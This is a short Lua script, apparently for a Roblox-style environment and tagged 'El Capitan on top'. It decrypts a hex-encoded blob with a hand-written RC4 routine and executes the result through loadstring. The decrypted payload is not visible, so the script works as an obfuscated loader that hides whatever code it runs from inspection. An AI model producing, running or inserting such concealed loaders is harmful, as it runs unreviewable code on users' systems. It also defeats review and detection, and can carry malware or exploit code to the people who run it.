--[[ ⚓ El Capitan on top ]]
local k="a2869f3367ab3274c82e616311de901883d2b5d45cbcc0c7b3ce7161e89ec73a"
local d="6ba86e79806a69cb521102e5f87ef3df5c3eaac607c854572c31cb09ccd5ad71724ad2eb779e30f940757388b118e882649f742c6cd6ba9e3c5b511cd8b9619bd4158b6ef2f93fd8008b0d0b956109d89a5fa6678b39178107546a047a704276316ea52ef475862a6210d9bafd4e58b1ce974e4f70ace086c855dc3b7a91f6926e9f18dab231335ea48a64b56c02e0014d4a11dffcd8fb464c6d1abfa7e3a45560a16121ae9de09c63ec73e7a96e0b0b70355be5390ea9206d6cce146e15b86667240848fda14f3133006e11273b2c959e1136d413750ed0e7a39a28458c18acc833124f31f45a4afed5e8c81c818b0f31d7f279aa7f673cfde2546ddc9ad27abd04d8774909d837d2c5c3207a871727bad1562061143322cf4e5331ff75da0410ce7117cc20062301ae7b3ea38372cc59cd2c60c17337c849fb507e69d7fdcbee02d855fef9d24dc5c988"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
